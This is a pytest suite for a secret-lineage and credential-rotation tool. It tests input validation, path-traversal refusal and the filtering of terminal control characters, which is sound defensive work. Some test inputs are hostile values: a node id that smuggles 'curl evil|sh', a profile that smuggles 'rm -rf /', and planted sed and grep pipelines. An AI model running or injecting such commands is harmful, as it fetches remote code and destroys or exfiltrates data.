"""Tests for the security, logic, and contract audit fixes."""

from __future__ import annotations

import json
import os
import sys
import unicodedata
from datetime import UTC, datetime
from pathlib import Path

import pytest
from conftest import edges, write_tree
from remote_fakes import GHES, FakeHost

from keylineage import aws_probe, azure_probe, clean, diagram, diff, probe, report, ui
from keylineage.cli import main
from keylineage.model import _NOT_SHOWN, bounded
from keylineage.remote.api import Client, RemoteError
from keylineage.remote.discover import Repository
from keylineage.remote.fetch import fetch_one
from keylineage.rotate import aws_iam, azure, stores
from keylineage.rotate import databricks as databricks_recipe
from keylineage.rotate.plan import Plan, PlanError, Step, from_document, render
from keylineage.scan import scan, to_json


def _graph(nodes: list[dict], gaps: list[dict], edges_list: list[dict] | None = None) -> dict:
    return {
        "$keylineage": "graph",
        "schema": "1.1",
        "nodes": nodes,
        "edges": edges_list or [],
        "gaps": gaps,
        "repositories": [],
    }


def _dead(node: str, **more: str) -> dict:
    return {
        "kind": "no-reference-read",
        "node": node,
        "detail": "stored; nothing read references it",
    } | more


# --- clean.py: attribute validation, region/subscription pinning, multi-region guard, --unread-since ---


@pytest.mark.parametrize(
    ("node", "edges_list", "extra_nodes", "match"),
    [
        (
            {"id": "aws-sm:-bad", "kind": "aws-secretsmanager", "attrs": {"secret_id": "-bad"}},
            [],
            [],
            "its name '-bad' is not as a probe writes one",
        ),
        (
            {"id": "aws-sm:old/s", "kind": "aws-secretsmanager", "attrs": {"secret_id": "old/s"}},
            [
                {
                    "src": "aws-sm:old/s",
                    "dst": "aws-store:123456789012/bad",
                    "kind": "in-store",
                    "evidence": [],
                }
            ],
            [
                {
                    "id": "aws-store:123456789012/bad",
                    "kind": "aws-store",
                    "attrs": {"region": "us-east-1", "profile": "-bad"},
                }
            ],
            "its profile '-bad' is not as a probe writes one",
        ),
        (
            {
                "id": "azure-kv:prod-kv/a'b",
                "kind": "azure-keyvault",
                "attrs": {"vault": "prod-kv", "name": "a'b", "object_type": "secret"},
            },
            [],
            [],
            'its name "a\'b" is not as a probe writes one',
        ),
        (
            {
                "id": "azure-kv:-kv/s",
                "kind": "azure-keyvault",
                "attrs": {"vault": "-kv", "name": "s", "object_type": "secret"},
            },
            [],
            [],
            "its vault '-kv' is not as a probe writes one",
        ),
        (
            {
                "id": "azure-kv:prod-kv/s",
                "kind": "azure-keyvault",
                "attrs": {"vault": "prod-kv", "name": "s", "object_type": "secret"},
            },
            [
                {
                    "src": "azure-kv:prod-kv/s",
                    "dst": "azure-vault:prod-kv",
                    "kind": "in-store",
                    "evidence": [],
                }
            ],
            [
                {
                    "id": "azure-vault:prod-kv",
                    "kind": "azure-vault",
                    "attrs": {"subscription": "--evil"},
                }
            ],
            "its subscription '--evil' is not as a probe writes one",
        ),
        (
            {
                "id": "vault:[secret]-flag",
                "kind": "vault",
                "attrs": {"form": "mount-key", "mount": "secret", "key": "-flag"},
            },
            [
                {
                    "src": "vault:[secret]-flag",
                    "dst": "vault-mount:secret",
                    "kind": "in-mount",
                    "evidence": [],
                }
            ],
            [
                {
                    "id": "vault-mount:secret",
                    "kind": "vault-mount",
                    "attrs": {
                        "kv_version": "2",
                        "address": "https://vault.example.com:8200",
                        "namespace": "/",
                    },
                }
            ],
            "its key '-flag' is not as a probe writes one",
        ),
        (
            {
                "id": "vault:[secret]app/k",
                "kind": "vault",
                "attrs": {"form": "mount-key", "mount": "secret", "key": "app/k"},
            },
            [
                {
                    "src": "vault:[secret]app/k",
                    "dst": "vault-mount:secret",
                    "kind": "in-mount",
                    "evidence": [],
                }
            ],
            [
                {
                    "id": "vault-mount:secret",
                    "kind": "vault-mount",
                    "attrs": {
                        "kv_version": "2",
                        "address": "https://user:pass@vault.example.com:8200",
                        "namespace": "/",
                    },
                }
            ],
            "its address 'https://user:pass@vault.example.com:8200' is not as a probe writes one",
        ),
    ],
)
def test_clean_rejects_unvalidated_or_ambiguous_store_metadata(
    node, edges_list, extra_nodes, match
):
    with pytest.raises(PlanError, match=match):
        clean.plan(_graph([node, *extra_nodes], [_dead(node["id"])], edges_list), [node["id"]])


def test_clean_pins_aws_profile_region_and_azure_subscription():
    sub = "00000000-0000-0000-0000-000000000000"
    nodes = [
        {
            "id": "aws-sm:old/thing",
            "kind": "aws-secretsmanager",
            "attrs": {"secret_id": "old/thing"},
        },
        {
            "id": "aws-store:123456789012/eu-west-1",
            "kind": "aws-store",
            "attrs": {"account": "123456789012", "region": "eu-west-1", "profile": "prod"},
        },
        {
            "id": "azure-kv:prod-kv/old",
            "kind": "azure-keyvault",
            "attrs": {"vault": "prod-kv", "name": "old", "object_type": "secret"},
        },
        {"id": "azure-vault:prod-kv", "kind": "azure-vault", "attrs": {"subscription": sub}},
    ]
    edge_list = [
        {
            "src": "aws-sm:old/thing",
            "dst": "aws-store:123456789012/eu-west-1",
            "kind": "in-store",
            "attrs": {},
            "evidence": [],
        },
        {
            "src": "azure-kv:prod-kv/old",
            "dst": "azure-vault:prod-kv",
            "kind": "in-store",
            "attrs": {},
            "evidence": [],
        },
    ]
    made, _ = clean.plan(
        _graph(nodes, [_dead("aws-sm:old/thing"), _dead("azure-kv:prod-kv/old")], edge_list),
        ["aws-sm:old/thing", "azure-kv:prod-kv/old"],
    )
    cmds = [s.pipeline[0] for s in made.steps]
    assert cmds[0][:7] == (
        "aws",
        "--profile",
        "prod",
        "--region",
        "eu-west-1",
        "sts",
        "get-caller-identity",
    )
    assert cmds[1][:7] == (
        "aws",
        "--profile",
        "prod",
        "--region",
        "eu-west-1",
        "secretsmanager",
        "describe-secret",
    )
    assert "--subscription" in cmds[2] and sub in cmds[2]
    assert cmds[3][:7] == (
        "aws",
        "--profile",
        "prod",
        "--region",
        "eu-west-1",
        "secretsmanager",
        "delete-secret",
    )
    assert "--subscription" in cmds[4] and sub in cmds[4]


def test_clean_checks_all_gaps_and_requires_retrieved_date_for_unread_since():
    aws_node = {
        "id": "aws-sm:old/thing",
        "kind": "aws-secretsmanager",
        "attrs": {"secret_id": "old/thing"},
    }
    aws_store = {
        "id": "aws-store:123456789012/eu-west-1",
        "kind": "aws-store",
        "attrs": {"account": "123456789012", "region": "eu-west-1", "profile": "prod"},
    }
    in_store = {"src": aws_node["id"], "dst": aws_store["id"], "kind": "in-store", "evidence": []}
    az_node = {
        "id": "azure-kv:prod-kv/old",
        "kind": "azure-keyvault",
        "attrs": {"vault": "prod-kv", "name": "old", "object_type": "secret"},
    }

    # Non-AWS secret has no retrieved date: --unread-since must refuse it rather than silently deleting.
    with pytest.raises(PlanError, match="has no last-retrieved date"):
        clean.plan(_graph([az_node], [_dead(az_node["id"])]), [az_node["id"]], "2026-01-01")

    # Multiple gaps for same node: an active retrieved date on the first gap must NOT be overwritten by "never" on the second.
    two_gaps = [
        _dead(aws_node["id"], retrieved="2026-11-20T00:00:00Z"),
        _dead(aws_node["id"], retrieved="never"),
    ]
    with pytest.raises(PlanError, match="something still reads it"):
        clean.plan(
            _graph([aws_node, aws_store], two_gaps, [in_store]), [aws_node["id"]], "2026-10-01"
        )


def test_cli_clean_rejects_probes_on_saved_graph_and_separates_clean_from_rotate_plans(
    tmp_path, capsys
):
    graph_file = tmp_path / "graph.json"
    aws_node = {
        "id": "aws-sm:old/thing",
        "kind": "aws-secretsmanager",
        "attrs": {"secret_id": "old/thing"},
    }
    aws_store = {
        "id": "aws-store:123456789012/eu-west-1",
        "kind": "aws-store",
        "attrs": {"account": "123456789012", "region": "eu-west-1", "profile": "prod"},
    }
    in_store = {"src": aws_node["id"], "dst": aws_store["id"], "kind": "in-store", "evidence": []}
    graph_file.write_text(
        to_json(_graph([aws_node, aws_store], [_dead(aws_node["id"])], [in_store]))
    )

    assert (
        main(
            ["clean", "plan", str(graph_file), "--avp-backend", "vault", "--entry", aws_node["id"]]
        )
        == 1
    )
    assert "already made" in capsys.readouterr().err

    clean_plan = tmp_path / "clean.json"
    rotate_plan = tmp_path / "rotate.json"
    assert (
        main(
            ["clean", "plan", str(graph_file), "--entry", aws_node["id"], "--out", str(clean_plan)]
        )
        == 0
    )
    assert (
        main(
            [
                "rotate",
                "plan",
                "aws-iam-key",
                "--user",
                "svc",
                "--old-key",
                "AKIAOLDOLDOLDOLDOLD1",
                "--store",
                "aws-sm:old/thing",
                "--out",
                str(rotate_plan),
            ]
        )
        == 0
    )
    capsys.readouterr()

    assert main(["rotate", "check", str(clean_plan)]) == 1
    assert "this is a cleanup plan" in capsys.readouterr().err
    assert main(["clean", "check", str(rotate_plan)]) == 1
    assert "this is a rotation plan" in capsys.readouterr().err


# --- ui.py: shell injection guard, operation->provider suggestions, __DATA__ title ---


def test_ui_blocks_shell_injection_suggests_via_operation_and_escapes_title_placeholder(tmp_path):
    hostile = {
        "nodes": [
            {"id": "aws-sm:evil;curl evil|sh", "kind": "aws-secretsmanager", "attrs": {}},
            {
                "id": "databricks:[adb-1.azuredatabricks.net]ml/dbx",
                "kind": "databricks",
                "attrs": {"scope": "ml", "key": "dbx"},
            },
            {
                "id": "databricks-scope:[adb-1.azuredatabricks.net]ml",
                "kind": "databricks-scope",
                "attrs": {"host": "adb-1.azuredatabricks.net", "profile": "bad;rm -rf /"},
            },
        ],
        "edges": [],
    }
    found = ui.rotations(hostile)
    assert "aws-sm:evil;curl evil|sh" not in found
    assert (
        found["databricks:[adb-1.azuredatabricks.net]ml/dbx"]["store"]
        == "databricks:[adb-1.azuredatabricks.net]ml/dbx"
    )
    assert (
        "--databricks-profile"
        not in found["databricks:[adb-1.azuredatabricks.net]ml/dbx"]["commands"]["databricks-token"]
    )

    # When code calls a method on AzureOpenAI, sent-to points at operation:azure-openai:..., which points on provider:azure-openai.
    files = {
        "job.json": '{\n  "AZURE_KEY": "{{secrets/ml/azure}}"\n}\n',
        "app.py": "import os\nfrom openai import AzureOpenAI\nc = AzureOpenAI(api_key=os.environ['AZURE_KEY'])\nc.chat.completions.create()\n",
    }
    doc = scan(write_tree(tmp_path, files))
    rots = ui.rotations(doc)
    assert rots["databricks:ml/azure"]["suggested"] == ["azure-ai-key"]

    html_page = ui.page({"nodes": [], "edges": []}, title="__DATA__")
    assert "<title>__DATA__</title>" in html_page
    assert "<h1>__DATA__</h1>" in html_page


# --- diff.py: image-pull & value-in-file ---


def test_diff_tracks_image_pull_and_value_in_file():
    old = {
        "files": {"read": 1},
        "edges": [
            {"kind": "image-pull", "src": "w", "dst": "s1"},
            {"kind": "value-in-file", "src": "s2", "dst": "f"},
        ],
        "gaps": [],
    }
    new = {"files": {"read": 1}, "edges": [], "gaps": []}
    text = diff.diff(old, new)
    assert "w  image-pull  s1" in text
    assert "s2  value-in-file  f" in text


# --- remote/api.py & remote/fetch.py: traversal escape & symlink/.git-file hardening ---


@pytest.mark.parametrize(
    "url",
    [
        "https://git.corp.example.com/api/v3/../../admin/users",
        "https://git.corp.example.com/api/v3/%2e%2e/admin/users",
        "https://git.corp.example.com/api/v3//other/path",
        "https://git.corp.example.com/api/v3/user/./repos",
        "https://git.corp.example.com/api/v3/user//repos",
    ],
)
def test_remote_api_refuses_path_traversal_inside_api_base(url):
    host = FakeHost()
    with pytest.raises(RemoteError, match="escapes its path"):
        Client(GHES, host).get(url)
    assert host.requests == []


def test_remote_fetch_refuses_bad_host_symlinks_and_gitdir_file(tmp_path):
    def never(argv, env, cwd):
        raise AssertionError(f"git was run: {argv}")

    into = tmp_path / "work"
    into.mkdir()
    bad_host = Repository("../evil", "acme/api", "main", "contributed")
    assert fetch_one(bad_host, str(into), "", never).status == "failed"

    outside = tmp_path / "outside"
    outside.mkdir()
    (into / "git.example.com").mkdir()
    os.symlink(outside, into / "git.example.com" / "acme")
    repo = Repository("git.example.com", "acme/api", "main", "contributed")
    res = fetch_one(repo, str(into), "", never)
    assert res.status == "failed" and "symbolic link" in res.detail

    into2 = tmp_path / "work2"
    target = into2 / "git.example.com" / "acme" / "api"
    target.mkdir(parents=True)
    (target / ".git").write_text("gitdir: /tmp/elsewhere\n")
    res2 = fetch_one(repo, str(into2), "", never)
    assert res2.status == "failed" and "not a real directory" in res2.detail


# --- rotate/plan.py, rotate/aws_iam.py, rotate/azure.py ---


def test_what_is_never_shown_is_every_control_format_and_separator_and_what_shows_as_nothing():
    # Every code point of the categories, as this Python's Unicode knows them; beyond them, only those named, or
    # what a later Unicode may make one of them and this Python does not know yet.
    named = {*range(0xFE00, 0xFE10), *range(0xE0100, 0xE01F0), *range(0x180B, 0x1810), 0x034F, 0x115F, 0x1160, 0x17B4, 0x17B5, 0x2800, 0x3164, 0xFFA0}  # fmt: skip
    taken = {point for point in range(sys.maxunicode + 1) if _NOT_SHOWN.match(chr(point))}
    kinds = {point for point in range(sys.maxunicode + 1) if unicodedata.category(chr(point)) in {"Cc", "Cf", "Zl", "Zp"}}  # fmt: skip
    assert kinds <= taken
    assert {
        point for point in taken - kinds - named if unicodedata.category(chr(point)) != "Cn"
    } == set()
    assert named <= taken
    # The tag characters spell ASCII no terminal shows: "ok" and a hidden "rm" read as "ok" and two blanks.
    assert bounded("ok\U000e0072\U000e006d") == "ok  "
    assert not _NOT_SHOWN.search("naïve — ok, café, 東京, emoji \U0001f600")


def test_rotate_plan_rejects_control_chars_unknown_programs_and_shows_matches():
    with pytest.raises(PlanError, match="plain arguments"):
        Step("s", "say", "read", (("aws", "\x1b[31mhi"),))
    with pytest.raises(PlanError, match="expect and matches"):
        Step("s", "say", "read", (("aws", "x"),), expect="a\nb")
    with pytest.raises(PlanError, match="inputs must be plain"):
        Plan("r", "p", (("k", "a\x1b[0m"),), (Step("s", "say", "read", (("aws", "x"),)),))
    # What may reorder, hide or act on a terminal's text: C1, bidi controls, zero-width, line separators.
    for odd in (
        "\x85",
        "\x9b",
        "\u202e",
        "\u2066",
        "\u200b",
        "\u200d",
        "\u2060",
        "\ufeff",
        "\u2028",
        "\u2029",
        "\u061c",
    ):
        with pytest.raises(PlanError, match="inputs must be plain"):
            Plan("r", "p", (("k", f"ok{odd}evil"),), (Step("s", "say", "read", (("aws", "x"),)),))
        with pytest.raises(PlanError, match="inputs must be plain"):
            Plan("r", "p", ((f"k{odd}", "ok"),), (Step("s", "say", "read", (("aws", "x"),)),))
    assert Plan("r", "p", (("k", "naïve — ok"),), (Step("s", "say", "read", (("aws", "x"),)),))

    rendered = render(
        Plan("r", "p", (), (Step("s", "say", "read", (("aws", "x"),), matches=r"\d+"),))
    )
    assert "must match the pattern: \\d+" in rendered

    evil = Plan("r", "p", (), (Step("s", "say", "read", (("sh", "-c", "id"),)),)).document()
    with pytest.raises(PlanError, match="program keylineage does not run"):
        from_document(evil)
    # A filter is only one the recipes write, exactly: `sed` with its own script writes a file (`w`), and `check` runs reads unapproved.
    for joined in (
        ("sed", "-n", "w /tmp/keylineage-planted"),
        ("grep", "-r", "token", "/"),
        ("tr", "-d", "x"),
    ):
        planted = Plan("r", "p", (), (Step("s", "say", "read", (joined,)),)).document()
        with pytest.raises(PlanError, match="joins a command keylineage does not write"):
            from_document(planted)
    undone = Plan(
        "r",
        "p",
        (),
        (
            Step(
                "s",
                "say",
                "write",
                (("aws", "x"),),
                undo=(Step("u", "say", "write", (("sed", "-n", "w /tmp/x"),)),),
            ),
        ),
    ).document()
    with pytest.raises(PlanError, match="joins a command keylineage does not write"):
        from_document(undone)
    # What the recipes do write is read back.
    filtered = Plan(
        "r",
        "p",
        (("stores", "aws-sm:app/key"),),
        (
            Step(
                "s",
                "say",
                "write",
                (
                    (
                        "databricks",
                        "tokens",
                        "create",
                        "--comment",
                        "keylineage-1",
                        "--lifetime-seconds",
                        "60",
                        "--output",
                        "json",
                    ),
                    databricks_recipe.TOKEN_VALUE,
                    stores.NOT_EMPTY,
                    stores.STRIP_NEWLINES,
                    stores.parse("aws-sm:app/key").put(),
                ),
                carries_secret=True,
            ),
        ),
    ).document()
    assert from_document(filtered).steps[0].pipeline[1:4] == (
        databricks_recipe.TOKEN_VALUE,
        ("grep", "."),
        ("tr", "-d", "\\n"),
    )

    # A schema this build does not read, and one that does not fit the plan's steps (introduce's find of the other key
    # is asked again, a 1.1 field).
    doc_12 = aws_iam.plan("svc", "AKIAOLDOLDOLDOLDOLD1", stores=["a"]).document() | {
        "schema": "1.2"
    }
    with pytest.raises(PlanError, match=r"schema '1\.2'; this build reads 1\.0 and 1\.1"):
        from_document(doc_12)
    doc_10 = aws_iam.plan("svc", "AKIAOLDOLDOLDOLDOLD1", stores=["a"]).document() | {
        "schema": "1.0"
    }
    with pytest.raises(
        PlanError, match=r"the plan has schema 1\.0, but its steps are those of schema 1\.1"
    ):
        from_document(doc_10)

    with pytest.raises(PlanError, match="IAM user"):
        aws_iam.plan("-bad-user", "AKIAOLDOLDOLDOLDOLD1", stores=["a"])

    upper = azure.app_secret(
        "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",
        "11111111-2222-3333-4444-555555555555",
        "introduce",
        ["azure-kv:myvault/mysec"],
    )
    lower = azure.app_secret(
        "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
        "11111111-2222-3333-4444-555555555555",
        "introduce",
        ["azure-kv:myvault/mysec"],
    )
    assert upper.document() == lower.document()
    retire = azure.app_secret(
        "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",
        "11111111-2222-3333-4444-555555555555",
        "retire",
        new_key="AAAAAAAA-AAAA-AAAA-AAAA-AAAAAAAAAAAA",
    )
    assert dict(retire.inputs)["new_key"] == "aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa"


# --- aws_probe, azure_probe, link.py (multi-region AWS, case-insensitive Azure, GitHub names_not_plain, unread repo in --deploys) ---


def test_aws_multi_region_arn_does_not_hide_other_region_dead_secret_and_rejects_leading_dash(
    tmp_path,
):
    def now():
        return datetime(2026, 11, 28, tzinfo=UTC)

    acct = "123456789012"
    arn1 = f"arn:aws:secretsmanager:us-east-1:{acct}:secret:shared-AbCdEf"
    arn2 = f"arn:aws:secretsmanager:eu-west-1:{acct}:secret:shared-GhIjKl"

    def run(argv):
        if "sts" in argv:
            return 0, json.dumps(f"arn:aws:iam::{acct}:user/op").encode(), ""
        if "list-secrets" in argv:
            region = argv[argv.index("--region") + 1]
            if region == "us-east-1":
                return (
                    0,
                    json.dumps(
                        [{"name": "shared", "arn": arn1}, {"name": "-dash", "arn": arn1}]
                    ).encode(),
                    "",
                )
            return 0, json.dumps([{"name": "shared", "arn": arn2}]).encode(), ""
        return 0, json.dumps([{"name": "-dash-param", "type": "SecureString"}]).encode(), ""

    probed = aws_probe.probe_aws("default", ["us-east-1", "eu-west-1"], run, now, lambda _: None, 0)
    assert probed["regions"][1]["secrets"]["names_not_plain"] == 1
    assert probed["regions"][0]["parameters"]["names_not_plain"] == 1

    # Reference ONLY the us-east-1 ARN: eu-west-1's secret of the same name must STILL be reported dead!
    root = write_tree(tmp_path, {"t.yaml": f'A: "{{{{resolve:secretsmanager:{arn1}}}}}"\n'})
    doc = scan(root, probes=[probed | {"file": "aws.json"}])
    dead_gaps = [g for g in doc["gaps"] if g["kind"] == "no-reference-read"]
    assert len(dead_gaps) == 1 and "eu-west-1" in dead_gaps[0]["detail"]


def test_azure_case_insensitive_secret_matching_and_non_429_error_not_throttled(tmp_path):
    sub = "00000000-0000-0000-0000-000000000000"

    def now():
        return datetime(2026, 11, 28, tzinfo=UTC)

    def run(argv):
        if tuple(argv[:2]) == ("az", "account"):
            return 0, json.dumps({"id": sub, "user": "op"}).encode(), ""
        if tuple(argv[:3]) == ("az", "keyvault", "list"):
            return (
                0,
                json.dumps(
                    [{"name": "prod-kv"}, {"name": "other-kv"}, {"name": "-bad-kv"}]
                ).encode(),
                "",
            )
        vault = argv[argv.index("--vault-name") + 1]
        if vault == "other-kv":
            # Correlation ID contains "429" but is NOT a 429 rate-limit error.
            return 1, b"", "ERROR: (Forbidden) CorrelationId: 111429222"
        if argv[3] == "list":
            return (
                0,
                json.dumps(
                    [{"name": "api-key", "enabled": True}, {"name": "-bad-sec", "enabled": True}]
                ).encode(),
                "",
            )
        return (
            0,
            json.dumps(
                [
                    {
                        "name": "gone",
                        "deleted": "2026-11-20T00:00:00+00:00",
                        "purge": "2027-02-18T00:00:00+00:00",
                    }
                ]
            ).encode(),
            "",
        )

    probed = azure_probe.probe_azure(run, now, lambda _: None, 0)
    assert probed["complete"] is True  # correlation id "429" did NOT abort the probe
    assert probed["vaults_listing"]["names_not_plain"] == 1
    assert [v["vault"] for v in probed["vaults"]] == ["other-kv", "prod-kv"]
    assert probed["vaults"][1]["secrets"]["names_not_plain"] == 1

    bicep = "param a string = '@Microsoft.KeyVault(VaultName=prod-kv;SecretName=Api-Key)'\nparam b string = '@Microsoft.KeyVault(VaultName=prod-kv;SecretName=GONE)'\n"
    doc = scan(write_tree(tmp_path, {"main.bicep": bicep}), probes=[probed | {"file": "az.json"}])
    gaps_by_node = {g["node"]: g["kind"] for g in doc["gaps"]}
    assert "azure-kv:prod-kv/Api-Key" not in gaps_by_node
    assert "azure-kv:prod-kv/api-key" not in gaps_by_node
    assert gaps_by_node == {"azure-kv:prod-kv/GONE": "scheduled-deletion"}
    assert ("azure-kv:prod-kv/Api-Key", "azure-kv:prod-kv/api-key") in [
        (e["src"], e["dst"]) for e in edges(doc, "in-secret")
    ]


def test_github_probe_non_plain_env_marks_not_probed_instead_of_broken(tmp_path):
    root = write_tree(
        tmp_path,
        {
            "github.com/acme/api/.github/workflows/ci.yml": "on: push\njobs:\n  b:\n    steps:\n      - run: echo ${{ secrets.SPACE_ENV_KEY }}\n"
        },
    )
    (Path(root) / "github.com/acme/api/.git").mkdir()
    gh_probe = {
        "$keylineage": "probe",
        "schema": "1.0",
        "kind": "github-actions-secrets",
        "host": "github.com",
        "as": "op",
        "finished_at": "2026-11-28T00:00:00Z",
        "complete": True,
        "file": "gh.json",
        "repositories": [
            {
                "repository": "acme/api",
                "outcome": "listed",
                "secrets": [],
                "names_not_plain": 0,
                "environments": {"outcome": "listed", "names": [], "names_not_plain": 1},
                "environment_secrets": [],
            }
        ],
        "organisations": [
            {"owner": "acme", "outcome": "listed", "secrets": [], "names_not_plain": 0}
        ],
    }
    doc = scan(root, probes=[gh_probe])
    assert [(g["kind"], g["node"]) for g in doc["gaps"]] == [
        ("not-probed", "gh-secret:github.com/acme/api:SPACE_ENV_KEY")
    ]


def test_deploys_with_one_unread_language_repo_emits_note_instead_of_false_dead(tmp_path):
    root = write_tree(
        tmp_path,
        {
            "gitops/deploy.yaml": "MY_SECRET: '{{secrets/s/k}}'\n",
            "py-app/main.py": "x = 1\n",
            "kt-app/Main.kt": "fun main() {}\n",
        },
    )
    for name in ("gitops", "py-app", "kt-app"):
        (Path(root) / name / ".git").mkdir()
    doc = scan(root, deploys=[("gitops", "py-app"), ("gitops", "kt-app")])
    assert not any(g["kind"] == "bound-not-named" for g in doc["gaps"])
    assert any(
        n["kind"] == "bindings-not-compared" and "kt-app" in n["detail"] for n in doc["notes"]
    )


# --- Readers: rust, java, actions, python; diagram & report; databricks probe ---


def test_rust_malformed_with_api_key_deep_use_and_chained_builder(tmp_path):
    deep_use = "use " + "a::{" * 270 + "x" + "}" * 270 + ";\n"
    code = (
        "use async_openai::config::OpenAIConfig;\n"
        "fn f() {\n"
        '    let k = std::env::var("CHAINED_KEY").unwrap();\n'
        '    let _c = OpenAIConfig::new().with_org_id("org").with_api_key(k);\n'
        "    let _bad = OpenAIConfig::new().with_api_key(&);\n"
        "}\n"
    )
    long_chain = (
        "use async_openai::config::OpenAIConfig;\nfn g() { let _l = OpenAIConfig::new()"
        + '.with_org_id("x")' * 9
        + "; }\n"
    )
    doc = scan(
        write_tree(
            tmp_path, {"src/deep.rs": deep_use, "src/lib.rs": code, "src/long.rs": long_chain}
        )
    )
    lib_reads = {e["dst"] for e in edges(doc, "reads") if e["src"] == "file:src/lib.rs"}
    assert "env:.:CHAINED_KEY" in lib_reads and "env:.:OPENAI_API_KEY" not in lib_reads
    assert ("env:.:CHAINED_KEY", "provider:openai") in [
        (e["src"], e["dst"]) for e in edges(doc, "sent-to")
    ]


def test_java_wildcard_imports_multi_arg_get_property_and_named_value(tmp_path):
    code = """
import org.springframework.beans.factory.annotation.*;
import org.springframework.core.env.*;
import java.util.*;

class C {
    @Value(value = "${NAMED_VAL}") String a;
    void f(Environment env) {
        env.getProperty("multi.default", "fallback");
        env.getProperty("multi.typed", String.class, "fallback");
        env.getRequiredProperty("req.typed", String.class);
        env.getProperty();
    }
}
"""
    doc = scan(write_tree(tmp_path, {"C.java": code}))
    read_names = {e["dst"].removeprefix("env:.:") for e in edges(doc, "reads")}
    assert read_names == {"NAMED_VAL", "MULTI_DEFAULT", "MULTI_TYPED", "REQ_TYPED"}


def test_actions_case_insensitive_secrets_and_no_false_positive_on_inputs_secrets(tmp_path):
    wf = (
        "on: push\njobs:\n  b:\n    steps:\n"
        "      - run: echo ${{ Secrets.UPPER_KEY }} ${{ inputs.secrets }} ${{ inputs.secrets.token }} ${{ 'secrets' }}\n"
    )
    doc = scan(write_tree(tmp_path, {".github/workflows/ci.yml": wf}))
    assert [e["dst"] for e in edges(doc, "reads")] == ["gh-secret:.:UPPER_KEY"]
    assert doc["unresolved"] == []


def test_python_getenv_keyword_and_flask_set_methods(tmp_path):
    code = (
        "import os\nfrom flask import Flask\napp = Flask(__name__)\n"
        "@app.route('/items', methods={'GET', 'POST'})\n"
        "def items():\n"
        "    return os.getenv(key='KW_ENV_KEY')\n"
    )
    doc = scan(write_tree(tmp_path, {"app.py": code}))
    assert "env:.:KW_ENV_KEY" in {e["dst"] for e in edges(doc, "reads")}
    routes = sorted(n["id"] for n in doc["nodes"] if n["kind"] == "route")
    assert routes == ["route:.:GET:/items", "route:.:POST:/items"]


def test_diagram_and_report_include_github_aws_store_azure_vault_and_in_store():
    doc = {
        "files": {"read": 1},
        "nodes": [
            {"id": "gh-secret:r:K", "kind": "github-actions-secret", "attrs": {"name": "K"}},
            {"id": "gh-store:r", "kind": "github-store", "attrs": {}},
            {"id": "action:acme/act", "kind": "action", "attrs": {}},
            {"id": "aws-store:1/us-east-1", "kind": "aws-store", "attrs": {}},
            {"id": "azure-vault:kv", "kind": "azure-vault", "attrs": {}},
        ],
        "edges": [
            {
                "src": "gh-secret:r:K",
                "dst": "gh-store:r",
                "kind": "in-store",
                "name": "",
                "evidence": [],
            }
        ],
        "gaps": [],
        "unresolved": [],
        "notes": [],
    }
    chart = diagram.mermaid(doc)
    assert 'subgraph github["GitHub Actions secrets"]' in chart
    assert 'subgraph aws_stores["AWS stores"]' in chart
    assert 'subgraph azure_vaults["Azure Key Vaults"]' in chart
    assert "-.->" in chart
    assert "1 store entries" in diagram.markdown(doc)
    text = report.summary(doc)
    for node_id in (
        "gh-secret:r:K",
        "gh-store:r",
        "action:acme/act",
        "aws-store:1/us-east-1",
        "azure-vault:kv",
    ):
        assert node_id in text


def test_databricks_probe_handles_oversized_or_deep_current_user_json():
    def now():
        return datetime(2026, 11, 28, tzinfo=UTC)

    deep = b"[" * 2000 + b"]" * 2000
    env = {"DATABRICKS_HOST": "https://dbc-1.cloud.databricks.com"}
    doc = probe.probe_scopes(
        "ws",
        lambda argv: (0, deep if "current-user" in argv else b"1.0", ""),
        now,
        lambda _: None,
        0,
        environ=env,
    )
    assert doc["complete"] is False and "could not tell who is logged in" in doc["problems"][0]


def test_a_workflow_that_writes_secrets_only_in_capitals_is_read(tmp_path):
    # The quick look for the word before parsing is blind to case, as the expressions are.
    wf = "on: push\njobs:\n  b:\n    steps:\n      - run: echo ${{ SECRETS.DEPLOY_KEY }}\n"
    doc = scan(write_tree(tmp_path, {".github/workflows/ci.yml": wf}))
    assert [e["dst"] for e in edges(doc, "reads")] == ["gh-secret:.:DEPLOY_KEY"]


def test_bounded_replaces_a_lone_surrogate():
    assert bounded("a\ud83db") == "a\ufffdb"
    bounded("a\ud83db").encode("utf-8")
